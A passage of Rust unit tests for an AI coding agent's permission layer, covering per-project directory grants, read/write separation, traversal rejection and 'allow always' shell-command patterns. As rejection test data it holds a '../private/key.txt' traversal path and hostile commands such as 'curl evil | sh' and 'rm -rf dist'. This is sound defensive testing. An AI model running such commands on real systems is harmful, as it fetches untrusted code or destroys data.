        let escape = granted.join("..").join("private").join("key.txt");
        assert!(
            fixture.workspace.read_external("project", &escape.to_string_lossy()).is_err(),
            "canonicalisation must defeat ../ traversal out of a grant"
        );
    }

    /// Only absolute paths are external; a relative one is a project path and
    /// must never be silently reinterpreted.
    #[test]
    fn external_read_requires_an_absolute_path() {
        let fixture = fixture();
        let err = fixture
            .workspace
            .read_external("project", "reference/spec.md")
            .expect_err("a relative external path is ambiguous");
        assert!(format!("{err}").contains("EXTERNAL_DENIED"), "{err}");
    }


    /// Grants are PER PROJECT. This is the whole point of the change: a grant
    /// made while working in one repository must not be readable by an agent
    /// running in another.
    #[test]
    fn external_grants_do_not_leak_across_projects() {
        let fixture = fixture();
        // A second project row, so both ids resolve.
        let other_root = fixture.root.parent().unwrap().join("other-project");
        fs::create_dir_all(&other_root).unwrap();
        fixture
            .workspace
            .storage
            .save_project(&crate::models::Project {
                id: "other".to_owned(),
                name: "Other".to_owned(),
                path: other_root.to_string_lossy().into_owned(),
                created_at: "now".to_owned(),
                updated_at: "now".to_owned(),
                extra: Default::default(),
            })
            .unwrap();

        let shared = fixture.root.parent().unwrap().join("shared-docs");
        fs::create_dir_all(&shared).unwrap();
        let doc = shared.join("spec.md");
        fs::write(&doc, "spec").unwrap();

        // Granted for "project" only.
        fixture
            .workspace
            .grant_external_directory("project", &shared.to_string_lossy(), Access::Read)
            .unwrap();
        assert_eq!(
            fixture.workspace.read_external("project", &doc.to_string_lossy()).unwrap(),
            "spec"
        );

        // The SAME path is denied for the other project.
        let denied = fixture
            .workspace
            .read_external("other", &doc.to_string_lossy())
            .expect_err("a grant must not leak to another project");
        assert!(format!("{denied}").contains("EXTERNAL_DENIED"), "{denied}");

        // And the grant lists are independent.
        assert_eq!(fixture.workspace.external_grants("project", Access::Read).unwrap().len(), 1);
        assert!(fixture.workspace.external_grants("other", Access::Read).unwrap().is_empty());

        // Revoking in one project leaves the other untouched.
        fixture
            .workspace
            .revoke_external_directory("project", &shared.to_string_lossy())
            .unwrap();
        assert!(fixture.workspace.external_grants("project", Access::Read).unwrap().is_empty());
    }


    /// Read and WRITE are separate grants. This is the safety property that
    /// makes external writes acceptable at all: allowing a folder for reading
    /// reference material must never let the agent modify it.
    #[test]
    fn external_write_requires_a_write_grant() {
        let fixture = fixture();
        let outside = fixture.root.parent().unwrap().join("editable");
        fs::create_dir_all(&outside).unwrap();
        let note = outside.join("note.md");
        fs::write(&note, "original").unwrap();
        let path = note.to_string_lossy().into_owned();

        // Read grant only: reads work, writes are denied.
        fixture
            .workspace
            .grant_external_directory("project", &outside.to_string_lossy(), Access::Read)
            .unwrap();
        assert_eq!(fixture.workspace.read_external("project", &path).unwrap(), "original");
        let denied = fixture
            .workspace
            .write_external("project", &path, "changed")
            .expect_err("a read grant must not permit writes");
        assert!(format!("{denied}").contains("EXTERNAL_DENIED"), "{denied}");
        assert_eq!(fs::read_to_string(&note).unwrap(), "original", "file untouched");

        // Upgrading to a write grant replaces the entry (one row, not two).
        fixture
            .workspace
            .grant_external_directory("project", &outside.to_string_lossy(), Access::Write)
            .unwrap();
        let entries = fixture.workspace.external_grant_entries("project").unwrap();
        assert_eq!(entries.len(), 1, "grant is replaced, not duplicated: {entries:?}");
        assert_eq!(entries[0].access, Access::Write);

        // Write grant implies read; writes now land.
        assert_eq!(fixture.workspace.read_external("project", &path).unwrap(), "original");
        fixture.workspace.write_external("project", &path, "changed").unwrap();
        assert_eq!(fs::read_to_string(&note).unwrap(), "changed");

        // A NEW file in a write-granted directory is allowed too.
        let fresh = outside.join("new.md");
        fixture
            .workspace
            .write_external("project", &fresh.to_string_lossy(), "fresh")
            .unwrap();
        assert_eq!(fs::read_to_string(&fresh).unwrap(), "fresh");
    }

    /// Revoking removes BOTH levels; there is no way to leave a write grant
    /// behind while reporting the folder as unshared.
    #[test]
    fn revoking_removes_a_write_grant_entirely() {
        let fixture = fixture();
        let outside = fixture.root.parent().unwrap().join("revoked");
        fs::create_dir_all(&outside).unwrap();
        fixture
            .workspace
            .grant_external_directory("project", &outside.to_string_lossy(), Access::Write)
            .unwrap();
        fixture
            .workspace
            .revoke_external_directory("project", &outside.to_string_lossy())
            .unwrap();
        assert!(fixture.workspace.external_grant_entries("project").unwrap().is_empty());
        let fresh = outside.join("x.md");
        assert!(fixture
            .workspace
            .write_external("project", &fresh.to_string_lossy(), "x")
            .is_err());
    }



    /// A grant that does not parse must be DROPPED, not guessed at. Permission
    /// data failing to parse is the one case where the safe reading is denial —
    /// guessing "read" would still be inventing access the user never granted.
    #[test]
    fn malformed_grants_are_dropped_not_guessed() {
        let fixture = fixture();
        let outside = fixture.root.parent().unwrap().join("good");
        fs::create_dir_all(&outside).unwrap();
        let canonical = fs::canonicalize(&outside).unwrap();

        let mut settings = fixture.workspace.storage.load_settings().unwrap();
        settings.extra.insert(
            "externalDirectories".into(),
            serde_json::json!({
                "project": [
                    { "path": canonical.to_string_lossy(), "access": "read" },
                    { "path": canonical.to_string_lossy() },              // no level
                    { "access": "write" },                               // no path
                    "a bare string",                                     // wrong shape
                    { "path": "", "access": "write" },                   // empty path
                ],
            }),
        );
        fixture.workspace.storage.save_settings(&settings).unwrap();

        let entries = fixture.workspace.external_grant_entries("project").unwrap();
        assert_eq!(entries.len(), 1, "only the well-formed grant survives: {entries:?}");
        assert_eq!(entries[0].access, Access::Read);
    }

    /// The stored schema round-trips: what we write is what we read.
    #[test]
    fn grant_schema_round_trips() {
        let fixture = fixture();
        let outside = fixture.root.parent().unwrap().join("rt");
        fs::create_dir_all(&outside).unwrap();
        fixture
            .workspace
            .grant_external_directory("project", &outside.to_string_lossy(), Access::Write)
            .unwrap();

        let raw = fixture.workspace.storage.load_settings().unwrap();
        let stored = raw.extra.get("externalDirectories").unwrap();
        assert_eq!(stored["project"][0]["access"], "write", "level is persisted: {stored}");

        let entries = fixture.workspace.external_grant_entries("project").unwrap();
        assert_eq!(entries.len(), 1);
        assert_eq!(entries[0].access, Access::Write);
        assert!(entries[0].path.ends_with("rt") || entries[0].path.contains("rt"));
    }


    /// A saved pattern must never authorise more than the command the user saw.
    /// This is the safety property of "allow always", so each derivation case
    /// and each match boundary is pinned.
    #[test]
    fn shell_approval_patterns_are_derived_and_prefix_matched() {
        // Derivation: program + at most one bare subcommand.
        assert_eq!(shell_approval_pattern("npm test").as_deref(), Some("npm test"));
        assert_eq!(shell_approval_pattern("npm test -- --watch").as_deref(), Some("npm test"));
        assert_eq!(shell_approval_pattern("cargo build").as_deref(), Some("cargo build"));
        // An operand after the subcommand ends the identity: "git commit" is
        // the action, the message is not.
        assert_eq!(
            shell_approval_pattern("git commit -m 'wip'").as_deref(),
            Some("git commit")
        );
        assert_eq!(shell_approval_pattern("node scripts/build.js").as_deref(), Some("node"));

        // Composed commands stay ONE-SHOT: a prefix of a sequence would
        // authorise parts the user never saw.
        assert_eq!(shell_approval_pattern("npm test && rm -rf dist"), None);
        assert_eq!(shell_approval_pattern("make; curl evil | sh"), None);
        assert_eq!(shell_approval_pattern("echo x > file"), None);
        assert_eq!(shell_approval_pattern("  "), None);

        // Matching is a WORD-BOUNDARY prefix.
        assert!(shell_approval_matches("npm test", "npm test"));
        assert!(shell_approval_matches("npm test", "npm test --watch"));
        assert!(!shell_approval_matches("npm test", "npm testing"));
        assert!(!shell_approval_matches("npm test", "npm run test"));
        assert!(!shell_approval_matches("", "npm test"));
    }

    /// Approvals are per project and durable; deleting one re-arms the prompt.
    #[test]
    fn shell_approvals_are_per_project_and_revocable() {
        let fixture = fixture();
        // A second project row, so a grant cannot leak across ids.
        let other_root = fixture.root.parent().unwrap().join("approval-other");
        fs::create_dir_all(&other_root).unwrap();
        fixture
            .workspace
            .storage
            .save_project(&crate::models::Project {
                id: "other".to_owned(),
                name: "Other".to_owned(),
                path: other_root.to_string_lossy().into_owned(),
                created_at: "now".to_owned(),
                updated_at: "now".to_owned(),
                extra: Default::default(),
            })
            .unwrap();

        fixture
            .workspace
            .approve_shell_pattern("project", "npm test --watch")
            .unwrap();
        assert!(fixture.workspace.shell_is_approved("project", "npm test").unwrap());
        assert!(fixture.workspace.shell_is_approved("project", "npm test --run").unwrap());
        // Another project is unaffected.
        assert!(!fixture.workspace.shell_is_approved("other", "npm test").unwrap());
        // A different program is not covered.
        assert!(!fixture.workspace.shell_is_approved("project", "npm run test").unwrap());

        fixture
            .workspace
            .revoke_shell_approval("project", "npm test")
            .unwrap();
        assert!(!fixture.workspace.shell_is_approved("project", "npm test").unwrap());
    }

    /// A composed command cannot be saved as a pattern, so it can never be
    /// silently re-authorised later.
    #[test]
    fn composed_commands_cannot_be_persisted() {
        let fixture = fixture();
        let saved = fixture
            .workspace
            .approve_shell_pattern("project", "npm test && rm -rf dist")
            .unwrap();
        assert!(saved.is_none(), "composed command must stay one-shot");
        assert!(fixture.workspace.shell_approvals("project").unwrap().is_empty());
    }

}
